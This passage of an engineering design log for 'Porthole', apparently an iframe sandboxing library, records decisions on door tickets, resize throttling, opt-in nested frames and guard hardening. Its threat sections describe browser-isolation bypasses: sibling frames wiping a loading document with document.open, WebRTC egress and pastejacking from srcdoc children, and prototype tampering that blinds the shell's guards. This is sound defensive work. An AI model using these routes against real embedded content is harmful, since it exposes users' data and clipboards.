`MAX_RESTARTS`. **Every display ends with an outcome** (the host's contract): a restart doesn't
start the clock again (one `loadTimeoutMs` per loading episode, from its first run until it has an
outcome; an outcome, or the host's `reload()`, begins a new one), and a frame stopped once its
restarts ran out is `blocked: error` (its `contentError` as before). Before, a sibling that wiped a
display again and again left it with no outcome and no timeout (Cato, on WebKit, 2026-10-30). **On
WebKit the sibling probes' attack lands only sometimes** (measured in CI, 2026-10-30): in most runs
every `document.open` A tried into B's loading document threw, and in some A got in (under the
`door-silence` control it wiped B, and B was `blocked: framing`, the weakening caught). So
`[sibling-inject]`, `[sibling-reload]`, `[sibling-wipe]` and `[proxy]` check their positive control
on every run (`requireReach`): A's write counts only into a document still being parsed (`loading`;
by `interactive` B's inline shell has run and may have spoken: on WebKit `[proxy]` got in that late);
when A got in in time they are judged as on every engine (unweakened: pass;
under a control: fail); when every try was refused they skip with the measurement, never pass, and
their controls take that skip as held on WebKit (`measured`, `leak/controls.ts`; Tenny and Cato).
P125's rule doesn't depend on any of this — no frame status of a served non-nested frame is taken
on any engine — and WebKit's refusal is never a premise of it. Retest with each WebKit version. Nested displays (their shell is on a label of its own, P114), url mode and opaque
frames are unchanged: a nested page's shell keeps P124's ordering rule, a url-mode app's word is
taken as before (S6), an opaque frame's every status is the content's (rule 1).

**Server.** `issue` mints the content ticket as today **plus a door ticket** (`TicketRecord.door:
true`, same grant and TTL, a JSON field, no D1 migration) for those kinds, and returns `door: { url
}` in the `FrameLocation`. `/__porthole/door/<key>` → `serveDoor`: takes the door ticket (single
use, bound to label and key, `record.door === true`, refusing an entry or hop ticket), then runs
the **same** `denied`/authorize, document and entry checks `serveDocument` runs for the same grant,
and answers `doorPage` (`open`) or `doorStatusPage` (401 session / 403 denied+code / 404 not-found /
500 error). Both carry `default-src 'none'; script-src 'sha256-…'; base-uri 'none'; form-action
'none'; sandbox allow-scripts; frame-ancestors <hostOrigins>`, `no-store`, `no-referrer`, `nosniff`,
`noindex`, and no cookie (the inline script by hash, since `'self'` is unreliable in an opaque
document). **Invariant: the door and the content route run the same checks for the same grant** —
`serveDocument` keeps taking its own ticket and running `authorize` and the document checks itself
(P050, its data's wall), so the door only reports. `serveDocument` refuses a door ticket; the door
refuses a content, entry or hop ticket; a nested page's label serves no door.

**Before any frame: the host asks `issue`.** A clean address (P068) is for a top-level tab. A host
that shows what one names in a frame resolves it first through its issue endpoint (`{ address }`:
`client.resolve(address)`, `<PortholeView address>`), which maps the address as its tab's
authorize would (the naming's `scopeOf`, `entry.at`, then `access`) and answers before any frame: a
location with its door (and, for a file set's page below its version, a frame that opens at that
page, the door checking the same page), or the refusal the tab would get. A refusal from the host's
own issue endpoint is the display's outcome, one to one with the status pages it replaces, the
fallback's wording unchanged: **401 → `blocked: sign-in`, 403 → `blocked: denied` (with the host's
reason code, only from the answer's own `error.reason`), 404 → `blocked: not-found`**, with no host
error. Every other failure (a 5xx, a network error, a malformed answer) is the host's own: `blocked:
locate` and a `locate` host error, never `denied`; a backend that never answers within
`loadTimeoutMs` is a `timeout`. This applies to every locate, an instance's too. No frame is made
for any of them. In a frame, `cookies`, an expired entry state and redeem's `session`/`denied` no
longer occur: an issued frame carries its access in its ticket and sealed address (P025, P083).

**A location with no door is refused.** For a served, non-nested config, `createHost` builds no
frame for a location without a `door` (an older server, a locator that drops it, a clean address
someone framed): `blocked: locate`, and a host error of kind **`door`** naming the fix ("a served
display needs a door from issue; a clean address is for a tab: resolve it with `client.resolve` or
`<PortholeView address>`"). One rule for both cases; nothing infers a door's word from anything
else. The door's load-bearing check is that it is on the display's own origin (the one its issue
located) and came with that issue; its path is pinned to `/__porthole/door/` for now, in a check of
its own, so relaxing the path later (a content Worker's own route) can't drop the origin check.

**Compatibility.**

| Host \ server | Old (no `door`) | New (`door`, `issue { address }`) |
| --- | --- | --- |
| Old (P124) | P124 as before (exposed, P124-1) | `door` ignored (its ticket expires unused): P124 as before; a framed clean address gets a page with no status at all |
| New (P125) | **refused before any frame**: `blocked: locate`, `door` host error | P125 |

No fallback to P124's rule, no option, no knob (PRINCIPLES 1, 8). **Deploy order: the server/Worker
first, then the host** (a hard requirement in ADOPTING). A custom locator must pass `door` through,
and must issue anew for every run. No grace release for a framed clean address: no documented flow
(`portholeClient`, `PortholeView`, the examples) ever framed one, and the one undocumented way
(`createHost` given a hand-built clean URL) is refused with a message naming the fix (CHANGELOG).

**Removed from here on.** P068's in-frame branch: the content origin answers a clean address asked
from a frame (`Sec-Fetch-Dest: iframe` or `frame`) with Porthole's "open this in a new tab" page,
never a trip to the app, and so does the app's authorize route asked from a frame; that page carries
the status pages' policy (`default-src 'none'`, `frame-ancestors` the host origins) with no
`script-src` and no script at all. And the transport's `also` channel (a frame's status heard from
the host's own origin, P068): a frame is heard from its own window and its located origin alone. No
negative control needs either (`content-status` takes out the strict rule, not a channel).

**A `load` event is not a committed document** (required reading for any future timing exception).
Before choosing the issue-first rule, an exception was weighed for a framed clean address: take a
frame status from the host's own origin, on the frame's first load, before anything else. It fails:
a document wiped and navigated while it parses never fires `load`. Measured on Chromium (a framed
document that runs `document.open(); location.href = <a host-origin page that posts a status>`
during parse): the status arrived with `loadsSoFar=0`, then `load#1`. So a same-scope sibling that
writes into a signed-in clean-address display before its shell's hello could send it to another
clean address of the scope, and the host's honest page there (`sign-in`, `denied`) would be taken as
this display's first word. A host can count `load` events; it can't see committed documents. Any
rule that reads "the first load" as "the first document" re-opens P124-1.

**Folded in.** P124-2: `checkFileSet`/`admitFiles`/`lintFiles` refuse an entry that isn't `.html`
or `.htm` (code `entry`); a stored set whose entry isn't a page answers Porthole's `not-found`
status page, and the door says `not-found` (so an old host, which has no door, still gets Porthole's
word, not an inert file that says nothing). P124-3: the one `frame-status` control is split per the
design's §4 table (`content-status`, `door-status`, `door-silence`, `door-opaque`,
`frame-status-order`).

**What holds the door (after the audit of P125, Ferryman).** A sibling of the scope does get the
live door's `WindowProxy` while it loads (`top[i]`): it can read its `length` and post to it
(nothing listens). The wall is three things, each measured: reading the door's document throws a
`SecurityError` (it is opaque: the frame's `sandbox` attribute and the door answer's CSP `sandbox`
each make it so on its own); setting or replacing its `location` throws a `SecurityError` (the
sibling's own sandbox sets the sandboxed navigation flag: it navigates no frame that isn't its own);
and the door has no name, so `window.open(url, name)`, a link's or a form's `target` reach nothing.
Behind them, the host takes the door's word from the opaque origin (`"null"`) alone. One slip
changes nothing: removing one sandbox token leaves the other; removing both makes every served
display `framing` (the honest door then speaks from the content origin, which the host doesn't hear:
fail closed). Only opacity and the `"null"` check removed together let displays work while a sibling
reads the live door and rewrites it into Porthole's own status page, which then says `blocked:
session` from the door's window: that is the `door-opaque` control, and `[door-reach]` (which does
exactly that, with a lingering door) fails under it. An earlier draft of this entry said a sibling
never meets a live door; it does. `[sibling-reload]` is Ferryman's reload probe (a sibling reloads a
loaded display and speaks first in its next run), red under `door-status` and `content-status`.

**A locator issues anew for every run.** A door ticket opens one door. A host whose locator returns
the same location every run used to restart through the session cookie; now its restart's door says
`blocked: session`, and a sibling could force that by reloading the display. `createHost` tells the
host (`hostError` kind `locate`, "a locator must issue anew for every run") when a run is located at
an address an earlier run used; the outcome is unchanged, the server's word (ADOPTING, CHANGELOG).

**Costs accepted** (THREAT_MODEL S7, the premise being a scope its author controls): one extra
request and a ~1 KB document per mount, and about one RTT of added latency (sequential). A sibling
of a scope can still spend a display's three restarts, force it to a timeout ("This is taking too
long", no link), deface it, and read a sandbox-proxy view's HTML once it is sent — the known costs
of sharing a scope, not a forged sign-in with a link out.

**Planned, not in this release:** a host-only **parallel-mount** variant (the door and the content
frame opened together, the door's `blocked` winning even after `loaded`, door silence meaning
`framing` only before a hello, content statuses still never taken), measured against the sequential
default before either is chosen. It is a later commit; nothing of the server or the wire changes for
it. *(Shipped 2026-12-03 in P161 for platforms setting `supportsHiddenSurface: true` — including
`webPlatform`: the content frame mounts hidden and inert (`visibility: hidden`, `opacity: 0`,
`pointer-events: none`, `inert`, `aria-hidden="true"`) in parallel with the door, queues every
incoming content message (up to `HELD_MOST`, dropping any overflow rather than replaying it) and load event at a single surface chokepoint so nothing reaches the
bridge, `consent`, `show`, `resize`, `page`, or any host event until the door answers `open`, and
tears down unseen if the door answers `blocked`, `framing`, or `timeout`. Accepted residual: before
the door answers `blocked`, the hidden content frame's scripts already ran, so actions that do not
cross the host boundary — such as CSP-allowed network requests or audio if autoplay is permitted —
can still occur.)*

**Revisit when** a host needs a later block told in a display with files (then: start it again on a
dropped status, its next run's first door says it), url mode gets a shell of Porthole's on the app's
origin, or the parallel-mount variant is measured and chosen.

## P126 · 2026-10-30 · The door's answer for a grant: hosts that sign their own tickets · Accepted

**Amends P125.** P125's door is answered by `/server` (`serveDoor`) once it takes the door's own
ticket, or by a host's content Worker that takes that ticket itself. Raft signs its own tickets on
its server and verifies them in its content Worker: at request time it holds no Porthole ticket, so
it can neither present one to `serveDoor` nor reproduce the door's checks without copying them
(Tenny and Remy, #wg-opensource, 2026-10-30).

**Decision.** `PortholeServer.doorAnswer(instance, grant, request?, at?)` — a function on the
object `createServer` returns, **not a route** — returns exactly the Response `serveDoor` answers
for that instance and grant once its ticket step is done: the content route's checks for the grant
(the host's `authorize` check → 403 `denied` with its code; the document and its version, a file
set's entry being a page, the page `at` names → 404 `not-found`; a failure → 500 `error`; a method
other than GET/HEAD → 405), answered with `doorResponse` (open) or `doorStatusResponse`, with the
door's CSP (`sandbox allow-scripts`, `frame-ancestors` the host origins), `no-store` and no cookie.
`serveDoor` now takes and checks its ticket (single use, bound to label and key, a door ticket,
never an entry or hop ticket, no door on a nested page's label: all as in P125) and then answers
through the same code (`answerDoor`), so there is one answer, not two kept in step. `doorAnswer`
never takes a ticket; it validates the instance and grant as `issue` does, and throws for an
instance with no door (a nested page, a url-mode app). `request` is what `authorize.check` is
handed; default, a GET of the door on the instance's origin.

**Threat.** None re-opened. The ticket is how `/server` knows a request was admitted; `doorAnswer`
is for a caller that has authenticated the request and established the grant itself (its own
ticket, verified in its Worker), as a host does before it calls `issue`. Nothing reaches it from
the network that the host didn't route there, and its answer is the one `serveDoor` gives for the
same grant, so the door says no more to its frame than P125's does. A host that calls it for a
request it didn't admit tells a request `open` that its content route then still refuses (P050:
the content route takes its own ticket and checks again), the same as a door ticket handed out
wrongly would.

**Conformance.** `served.domain.door`'s check (4) no longer builds a content URL from the door
path's last segment (a host's door path need not end in the content's key: Raft's is
`/__porthole/door/_raft`): it swaps the `ticket` parameters between one location's own `url` and
`door.url`, each path kept, and expects both refused (401), as before.

**Tested.** `test/server.test.ts` ("doorAnswer"): an allowed grant is open with the door's exact
CSP; denied with the host's code (the check handed the caller's request); not-found for a missing
version and for a file set whose entry isn't a page; HEAD and 405; what it throws; and `serveDoor`
and `doorAnswer` give byte-identical status, headers and body for the same grant (open for each
kind, denied, not-found, a page below a base). Reverse checks (2026-10-30): `serveDoor` answering
`open` inline without the checks, and `serveDoor` running the same checks inline but answering
with one more frame ancestor, each turn the identity test red (the second, that test alone).

**Revisit when** a host needs the door's answer to differ from its content route's (it must not:
P125's invariant), or Porthole verifies a host's own tickets itself.

## P127 · 2026-11-01 · A frame's size is taken at most once an animation frame after its first, and only when it changed · Accepted

From the audit of 2026-10-29 (C-1): `resize` has no gate (`capabilities.ts`), and the host applied
every `size-changed` a frame sent: `setHeight` (a reflow of the host's page, for a display not in
fill mode) and a `resize` to its listeners (the React binding re-renders on each). Porthole's shell
already measures once an animation frame and only when the height changed; content that speaks the
protocol itself need not, and could send thousands a second. Its reach is the tab showing it: it
reads nothing and touches no other display, but it can make that tab slow.

**Decision.** A run's first size is taken at once (until then its frame has no height of its own:
waiting a frame for it left the frame 0 px tall a frame longer than before, which the leak suite saw
on WebKit). After it, the host keeps the last size a frame sent and takes it on the next animation
frame of the container's window (at once where there is none): one `setHeight` and one `resize` an
animation frame at most, and none for a size the same as the last one taken (height and width). A
run started again drops a size still waiting and takes the new run's first size at once. Not a rate:
a rate would refuse an honest page's sizes during an animation, where taking the last one per frame
loses nothing a person can see.

**Threat.** None re-opened; a gate added. `resize` still has no `defaultGates`: what bounds it is the
host, for every config.

**Revisit when** a host needs every intermediate size (none does: the frame's height is all the host
draws), or `resize` gets a gate of its own.

## P128 · 2026-11-01 · A page's own nested frames, opted into: `nestedFrames: "own"` · Accepted

xxchan (product owner, Raft #proj-workspace:04df2a51, message 14100c19, 2026-11-01): Raft's
Artifacts should let a page have nested frames of its own, as Claude's Artifacts do. That means an
`<iframe>` of a file of the same artifact (the same version's files, by a relative address) and a
`srcdoc` frame load and run; frames of other sites stay blocked. He accepted the trade-off below
(a nested frame is a realm of its own that the shell's hardening never reaches, so WebRTC is
there; Claude has the same). It weakens a security default, so it is **opt-in per config**, and
every other host keeps today's behaviour without changing anything. Amends P006 (the shell's
defenses for channels a CSP doesn't cover: nested frames), P030 (guarded elements) and P082 (a set
page's `frame-src`), for configs that opt in only.

**Decision.**
- **The switch.** `PortholeConfig.nestedFrames: "none" | "own"` (`presets.*({ nestedFrames })`,
  a display kind's `options`). Absent or `"none"` is the default: the plan, the CSPs, the manual
  and the lint are the same as before. `"own"` is refused for url mode (no shell), for a nested page
  (`nested: true`, P111: its page is an opaque origin, which no `frame-ancestors` source matches, so
  none of its own files could be framed; not measured), and by `presets.liveWidget` (P079: no
  network of its own, and a child frame has WebRTC).
- **The shell** (`plan.nestedFrames: "own"`, step 3 of the runtime) keeps an `<iframe>` (HTML
  namespace) with a `srcdoc` attribute (which wins over any `src`), or whose `src`, resolved by the
  platform's URL parser against the document's base, is under the version's own files' address
  (`plan.files.base`, P082). Everything else is removed as before: `frame`, `frameset`, `object`,
  `embed`, `portal`, `fencedframe`; an iframe without `src` or `srcdoc` (its `about:blank`), or of
  another path of the origin, another origin, `data:`, `blob:` or `javascript:`. The rule is one
  pure function (`OWN_FRAME`, spliced into the runtime as `HELD_BACK` is) that uses no prototype
  method content could replace, given the attributes and the base through the platform's own
  getters, kept before content runs. A frame that is kept can't become one that isn't: a change to
  it (an attribute, an IDL setter such as `src`, an attribute node or map, `toggleAttribute`) that
  would make it so first takes it out of the document, synchronously, as P030 does for a link or
  meta; the observer watches `src` and `srcdoc` as the backstop. Opaque frames and single pages
  have no files: there only `srcdoc` frames are kept.
- **The CSP.** The frame's own policy is unchanged (`frame-src 'none'`): a `srcdoc` frame needs no
  source (P033 measured it loads under the embedding page's `frame-src 'none'`). A page of a file
  set opens `frame-src` to its version's files, the same source its scripts load from
  (`fileSetDirectives(config)`, `fileSetCspDirectives(…, opened)`): never another origin, never
  `'self'`, and not `child-src` (every engine Porthole supports reads frames from `frame-src`,
  P038). The embedding page's `frame-src` is unchanged.
- **The server.** Below a file set's base, `frame-ancestors` names the page's own origin before
  the app's, so the set's pages frame its files (`frame-ancestors` names every ancestor). The
  ticket's answer, the shell's own pages and every other display keep the app's origins alone.
  Every page of a set is served in the shell (P081), so a page of the set in a child frame has its
  own shell: it takes messages only from the host origins, which its parent isn't. That child
  realm is same-origin with its parent, which is content, so the parent can reach the child's
  built-ins before the child's shell captures them; the shell's "captured before content runs"
  hardening (P129) is not guaranteed there, which is part of what opting in gives up (below).
- **The lint.** `nested-frame` stays an error; under `"own"` it names only what never loads: a
  `<frame>`, `<object>` or `<embed>`, an iframe of another site (any scheme, `//`), of the origin's
  root (`/`), or with neither `src` nor `srcdoc`, and one with a relative `src` where there are no
  files. Its message says what does load. `lintFiles` looks an iframe's `src` up in the set.
- **The manual** says which frames load ("an <iframe> of one of the page's own files (a relative
  src) or with srcdoc loads, set before it is added"), from the same config
  (`test/agreement.test.ts`).
- **Raft** opts in on its artifact kind: `defineDisplays({ artifact: { preset: "artifact",
  options: { …, nestedFrames: "own" } } })` (`raftContentDisplays.ts` in the content Worker, and
  the web's `RAFT_ARTIFACT_DISPLAYS`, kept equal).

**Threat it re-opens** (for a config that opts in; accepted by xxchan).
- **A child frame is a realm of its own, where the shell never ran** (steps 1, 2, 5 and 6 of the
  runtime): in a `srcdoc` frame, and in the `about:blank` document every new iframe starts with
  (which a same-origin page reaches in the task that added it), the WebRTC constructors are there,
  so content can reach any STUN or TURN server outside `connect-src` and carry what it holds out
  (`webrtc 'block'` stops it only in an engine that honors it); resource hints there are not
  removed (a `dns-prefetch` or `preconnect` reaches any host); `document.write` works. In a served
  page (`allow-same-origin`), its kept frames are its own origin, so it reaches their realms
  directly; in an opaque frame, a child is a new opaque origin (the sandbox is inherited) whose own
  script still runs. In short: a page that opts in has WebRTC, and egress is closed only as far as
  CSP closes it (P006's other walls are the CSP's, and they hold in the child: it inherits its
  parent's policy, or, a page of the set, is served with its own).
- **The clipboard** (P051): the frame's `allow` denies `clipboard-read` and `clipboard-write`,
  and a child's features are its parent's at most, so the async Clipboard API stays closed. But
  the shell's guards don't run there: `execCommand("copy")` from a click in the child, and its
  copy and cut listeners, can put text the person didn't select on their clipboard
  (pastejacking), without `copyText` and the host's notice.
- **Navigation.** A child frame's navigations, its own or its parent's of it, are governed by its
  embedding document's `frame-src` (the page's): a set's page frames only its version's path, an
  opaque frame nothing. So a child carries data out by navigating only to its own version's path,
  which reaches the host's content server, as a fetch there does (P082, P084). A child that
  navigates the page itself is stopped by the page's navigation guard and the app's `frame-src`,
  as before (P079). The sandbox is inherited: no popups, forms, downloads, modals or top
  navigation in a child.
- **No new reach into the host.** A child is on the content's origin (or an opaque one); a
  file set's files now name that origin in `frame-ancestors`, which is the page's own: anything on
  it is already same-origin with the page.

**Why.** Pages people make with agents frame their own pages (a slide in a deck, a chart page in a
report) and draw demos in `srcdoc` frames, which Claude's Artifacts run; removing them breaks those
pages in Raft. Frames of other sites stay out: each would be a channel to its site.

**Rejected.** On by default (CLAUDE.md: never weaken a default silently; other hosts keep the
strict rule). Running Porthole's shell in `srcdoc` children: the page reaches a child's realm
before any script of ours could (its `about:blank`), so it would cost the page its frames' markup
and buy nothing against content that wants out. An allowlist of other origins (as MCP Apps'
`frameDomains`): not asked for, and each origin is a channel out.

**Tested** (written 2026-11-01, not yet run: run `pnpm check`, `pnpm test:leak` on Chromium, WebKit
and Firefox, and `test:controls own-frame-rule` and `frame-guard,sync-guard` before release).
Unit: `test/config.test.ts` (default off in every preset and plan; the refusals; a display kind's
option reaches its served and opaque configs), `test/shell.test.ts` (`OWN_FRAME`'s rule, case by
case; the plan), `test/files.test.ts` (a set's page frames its version's path only; served, its
files' `frame-ancestors` and the ticket's; `lintFiles`), `test/check.test.ts` (the lint),
`test/agreement.test.ts` (shell ↔ CSP ↔ manual, for a Raft-shaped and an inline config). Browser:
probes `4.own-external` (another site, a relative `src` with no files, `data:`, a plugin, an empty iframe:
none stays, the canary hears nothing), `4.own-turned` (a kept frame turned elsewhere by a setter,
an attribute, a map, `toggleAttribute` leaves), `4.own-default` (the same frames, without the
option: none runs), and `leak/served/files.spec.ts`'s "a page's own frames" (its own file, with its
shell, a srcdoc and a frame it made run; another site, `/`, `/__porthole/d/…`, `../../`, plugins
stay out; by default none). Negative control `own-frame-rule` (the rule keeps every iframe) fails
`4.own-external` and `4.own-turned`; `frame-guard,sync-guard` fails the three
probes that need a frame removed. Measured (CI, all three engines): under an opaque inline widget
a `srcdoc` child's scripts don't run (it inherits the frame's nonce policy), so there the option
keeps only frames that stay inert; on a served page (Raft's Artifacts) a `srcdoc` frame and a frame
of its own files load and run. The served case's frames of elsewhere stand on two walls, each
with its control: the shell's rule takes them out of the tree (`own-frame-rule` fails "stays out
of the tree"), and the page's `frame-src` (its version's path; a `srcdoc` child inherits it)
stops what a frame left there would load (`own-frame-rule,own-frame-src` fails "loads nothing"
too; the rule alone out, `frame-src` holds it). A served page's shell and CSP are made in the
served harness's process, so the two weakenings reach it there (the rule in `SERVED`, the header
rewritten by the harness): an earlier run edited only the sources the browser loads, so neither
reached a served page and the case looked held by "more than one wall" (CI, 9843f99: the combined
control blind on Chromium). `navigate-guard` and `file-self` alone leave it held, by the rule.

Also accepted (Tenny's review): a same-origin `srcdoc` child has its own realm's untouched natives
(`Document.prototype.write`, `Element.prototype.setHTMLUnsafe`, …) and can call them on the
parent's document, so the parent shell's own hooks (the `document.write` lock, the declarative
shadow DOM check) can be bypassed too, not only absent in the child. The CSP still closes the
network the same way, so no way out is added beyond those named above, but "the parent page's
guards stay whole" does not hold under `"own"`. A host's content origin must be the artifact's
alone (Raft: `w-<uuid>.<content domain>`, one per artifact), since a file set's `frame-ancestors`
names it.

**Revisit when** a host asks for frames of other origins (an allowlist, with its own channel
accepted), a nested page (P111) needs frames of its own, Claude's Artifacts change their rule, or
every engine closes WebRTC through CSP in every realm (then the trade-off is the clipboard's only).

## P129 · 2026-11-04 · The shell's guards call only built-ins captured before content runs · Accepted

**Decision.** Step 3's frame guard and its MutationObserver, the before-change backstop, and the
synchronous insertion and HTML-parse guards (`strip`, `admit`, the insertion wrappers, `watched`,
`beforeChange`, the `innerHTML`/`outerHTML`/`insertAdjacentHTML`/`execCommand` wrappers, the
attribute-turn guards) read every built-in they use through references captured before any content
runs, and call each one only through `callOf` — the DOM `nodeType`, `isConnected`, `parentNode`,
`childNodes`, `shadowRoot`, `localName`, `namespaceURI`, `baseURI` getters; `querySelectorAll` (by
node type), `remove`, `cloneNode`, `createTextNode`, `createElement(NS)`, `setAttributeNS`,
`removeAttribute`, `attachShadow`, the kept insertion methods; the `NodeList` `length` getter;
`WeakSet` `has`/`add`, `WeakMap` `get`/`set`; `MutationObserver.observe`; the `MutationRecord`
`addedNodes`/`type`/`target` and `Attr` `name`/`namespaceURI`/`value`/`ownerElement` getters. It
calls none of them as a member on an object content controls, and reaches none through
`Function.prototype.call`/`apply`/`bind`: `callOf` is `Reflect.apply` itself, kept before content
and invoked directly, so what the guard calls and with what is never seen by anything content later
puts on `Function.prototype`. It also walks and decides without any replaceable `Array`/`Object`
prototype method: live collections are indexed loops over the captured length getter (never
`Array.from`, `for…of`, or the spread, whose `Array.prototype[Symbol.iterator]` is replaceable), the
arguments it passes on are prototype-less lists given to `callOf`, and the positional decision in the
insertion wrappers is a lookup built before content, not `Array.prototype.indexOf`. This extends
P128's rule (which already read `matches`, `OWN_FRAME`'s inputs and the navigation getters this way)
and P030's guard to every built-in the guard touches. Default behaviour is unchanged; no config,
CSP, plan or manual moves.

**Why.** The guard inspects objects content controls, so it must not depend on anything content can
replace first — a prototype method or getter, the global `Array.from` or array iterator,
`Array.prototype.indexOf`, or `Function.prototype.apply`/`call`/`bind` — otherwise a page could make
the guard overlook a frame-like element it must remove. The invariant — **the shell's guards call
only built-ins captured before content runs** — is the property the fix establishes, and
`test/shell.test.ts` asserts it generically (the guard captures each built-in once, `callOf` is
`Reflect.apply` captured first, and the whole guard-and-wrapper region of the source makes no live
`.call(`, `.apply(`, `.bind(`, `.querySelectorAll(`, `.remove()`, `Array.from(`, `.cloneNode(`,
`.indexOf(`, `.forEach(` or `document.createTextNode(` call).

**Rejected.** Capturing only `matches` (P128's extent), or only the walk's getters and methods: the
insertion wrappers still reached built-ins through `.apply`, `.call` and `Array.prototype.indexOf`,
which content can replace to the same end. Leaving the walk on `Array.from`/`for…of`/the spread:
`Array.from` and `Array.prototype[Symbol.iterator]` are replaceable too. Checking a value and then
forwarding the original argument: the platform reads the argument again, so a value that converts
to a benign string when checked and a guarded one when the platform reads it would slip past; each
inspected name or value is pinned to a single conversion (`once`) and that reading is both checked
and forwarded.

**Where this does not reach.** The invariant is for a shell in its own realm, which runs first
there. Under `nestedFrames: "own"` (P128), a kept child frame is a realm the shell shares with
content that can reach it first: a page of a set in a child frame is same-origin with its parent,
and the parent is content, so it can touch that realm's built-ins before the child's shell captures
them. There the "captured before content runs" ordering is not guaranteed — as P128 records, a
config that opts in gives up the shell's defenses inside its own frames and stands on the CSP there.
This fix changes nothing about that trade-off; it holds for the top-level shell every config has.

**Tested** (written 2026-11-04; run `pnpm check` and `pnpm test:leak` on Chromium, WebKit and
Firefox before release). Unit: `test/shell.test.ts` (the capture table and the no-live-call
invariant). The leak suite's frame and hint probes (item 4, the served "own" cases) stand as the
behavioural check; a probe that replaces each captured built-in before inserting a nested frame,
with its negative control, belongs with the leak suite when the egress-probe harness is next
extended.

**Revisit when** a new built-in is used anywhere in the guard or a new guarded channel is added
(capture it the same way and extend the invariant test), or the leak suite gains the
per-built-in replacement probe.

## P130 · 2026-11-04 · Every insertion entry point is guarded, every subtree producer strips, and by default no frame-like element can be made · Accepted

**Decision.** The shell's frame guard (step 3, P030, P129) holds one invariant: **every insertion
entry point is guarded, every subtree producer strips before returning, and under the default
configuration no frame-capable element can exist in a content-reachable tree.** The list of entry
points and how each is guarded is [insertion-entry-points.md](insertion-entry-points.md);
`test/shell.test.ts` checks every row against the runtime.
- **Insertion.** Every DOM method or setter that connects a node runs its node arguments through
  the same synchronous `admit`/`strip`, whatever the parent (connected or detached), on built-ins
  captured before content runs and called through `callOf` (P129): the P030 methods, `moveBefore`
  where an engine has it, `HTMLSelectElement.add` and `HTMLOptionsCollection.add`, and the
  `document.body` and `HTMLTableElement` `tHead`/`tFoot`/`caption` setters (a refused value refuses
  the set: a setter has no harmless stand-in).
- **Producers.** Every API that hands content a subtree it can insert later strips it
  synchronously before it returns: `DOMParser.parseFromString` (every MIME type),
  `Document.parseHTMLUnsafe` and `Document.parseHTML`, `HTMLTemplateElement.content` (and what a
  template's `innerHTML` fills), `DOMImplementation.createHTMLDocument`/`createDocument`,
  `Range.createContextualFragment`, `XSLTProcessor.transformToFragment`/`transformToDocument`,
  `XMLHttpRequest` `responseXML` and a document `response`, `Document.importNode` (the clone) and
  `adoptNode` (the node; one that is itself frame-like is refused). `strip` enters what
  `querySelectorAll` doesn't: each template's content and each open shadow root's tree, at any
  depth (a work list, not recursion).
- **Creation, under the default configuration.** `createElement` and `createElementNS` refuse a
  `FRAMES` name (any case, any namespace, the local name after a prefix included) with a neutral
  error, as `document.write` is refused; so does `CustomElementRegistry.define` with an `extends`
  naming one (its constructor would make one). With the parsers stripped, nothing else makes a
  frame-like element (`cloneNode` and `importNode` copy trees that hold none; `Option`, `Image`
  and `Audio` make their own kinds), so the indexed setters that can't be wrapped
  (`select[i] = …`, `options[i] = …`, `length`) have nothing to connect. Under `nestedFrames:
  "own"` (P128) creation stays open and the guards decide when a frame is connected or changed.
  The manual says so from the same config ("making one in script throws", default only).
- **Markup methods the shell doesn't know** (one a later engine adds, on Element, ShadowRoot,
  Document, DocumentFragment or Range, with `HTML` in its name) are refused.
- **Editing.** A `beforeinput` listener the shell registers before content runs (on `window`,
  capturing, with the platform's own getters) cancels a paste, a drop, a replacement or a yank
  (`insertFromPaste`, `insertFromPasteAsQuotation`, `insertFromDrop`, `insertReplacementText`,
  `insertFromYank`) whose data carries any type but `text/plain`, and inserts its plain text
  through the editor's `insertText`, which carries no markup. Only the browser's own events are
  acted on. Composition events can't be cancelled and carry text alone.
- **Read once.** Every value a guard inspects and forwards passes as it is only if it is a string,
  number, boolean, bigint, `null` or `undefined` itself (`value === undefined`); anything else is
  converted once, and that reading is both checked and forwarded; a symbol, or a conversion that
  throws, is refused (`PASSES_AS_IS`, `ONCE`). `attachShadow`'s `init` is read field by field,
  once, into a fresh object with no prototype, which is all the platform is given.

**Why.** A guard that covers most entry points is as strong as the one it doesn't: the invariant
is stated over all of them, producers included, so a subtree can't reach the document by a route
the list doesn't name. Refusing creation makes the invariant hold for trees content builds by hand
too, where no producer is involved. Under the default configuration no page needs a frame-like
element: the lint already reports every one (`nested-frame`), and the guard removes them.

**Rejected.** Covering the indexed setters by stripping at the producers alone: a tree built by
hand is no producer's. Replacing a refused element with a placeholder at creation: a page would
get an element that silently isn't what it asked for; a refusal says why. Letting editing insert
markup and relying on the observer: the editor connects it before the observer's microtask.

**Under `nestedFrames: "own"`** the creation refusal doesn't apply, and P128's trade-offs stand.

**Tested** (written 2026-11-04, not yet run: run `pnpm check`, `pnpm test:leak` on Chromium,
WebKit and Firefox, and `test:controls` before release). Unit: `test/shell.test.ts` (every entry
of the list found in the runtime, the doc's rows and statuses matching; `PASSES_AS_IS` and `ONCE`
in isolation, fail-closed cases included; the creation refusal only under the default
configuration), `test/agreement.test.ts` (the manual's sentence, default only). The `sync-guard` negative control also takes out the creation refusal and the
producers' strips. The conformance probes that build a frame-like element with `createElement`
(4.light-dom, 4.sync-realm, the shadow-root and plugin cases, 4.own-default, 7.base-plugins,
14.shell, and the served egress case) count a refusal at creation under the default configuration
as the guard holding, and record it ("refused at creation"); with the refusal taken out (the
`sync-guard` control) they build the element as before.

**Revisit when** an engine adds an insertion or parsing entry point (add it to the list, the
runtime and the test), the default configuration is to allow frames, or the leak suite's probes
cover each row.

## P131 · 2026-11-04 · Find in page: the host's find bar, the shell's matches in a layer of its own (`find`) · Accepted

Raft's task: an Artifact viewer's find bar, like the thread panel's "search this thread": a query
box, previous and next, a "3/12" count, highlights, Escape closes. The host can't read a display's
text (its frame is another origin, opaque or the content's own), and the browser's own find gives
it no count, no UI of its own and no say over Cmd+F. Only the shell, in the frame, can find the
words and draw over them, so Porthole provides that part; the bar is the host's. Amends P118: the
React handle holds `find` and `clearFind` beside `clearSelection`. Holds to P129 and P130: the find
runtime calls only built-ins captured before content runs, and its layer's nodes go in only
through the guarded insertion methods (**Drawing**, below).

**Decision.**
- **A capability, `find`**, declared per config (`capabilities: { find: {} }`; in no preset by
  default; Raft opts in on its artifact kind). Served as an event, as `annotate` is; its default
  gate is a rate (120 a minute) on what the frame says unasked. The manual's entry tells the agent
  the person may search the page's words with the app's find bar (keep them as text) and that a
  page handling Cmd+F itself keeps the key (`test/agreement.test.ts` covers it). A url-mode app has
  no shell and declares no capability: find there is the browser's.
- **The protocol** (own-prefixed, P002; `FIND_METHODS`):
